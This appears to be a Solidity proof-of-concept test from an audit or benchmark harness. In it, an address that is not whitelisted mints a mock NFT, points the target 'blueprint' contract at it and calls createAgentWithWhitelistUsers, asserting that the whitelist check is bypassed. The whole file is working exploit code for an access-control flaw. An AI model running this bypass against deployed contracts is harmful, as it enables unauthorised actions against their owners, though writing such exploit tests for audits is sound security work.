// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_485_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        MockERC721 nft = new MockERC721();
        nft.mint(attacker, 1);
        blueprint.setNFTContractAddress(address(nft));

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        bytes32 pid = keccak256("nonWhitelistedProject");
        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithWhitelistUsers(bytes32,string,address,string,uint256)")),
            pid,
            "base64Proposal",
            address(0),
            "serverURL",
            uint256(1)
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: whitelist enforced");
    }
}
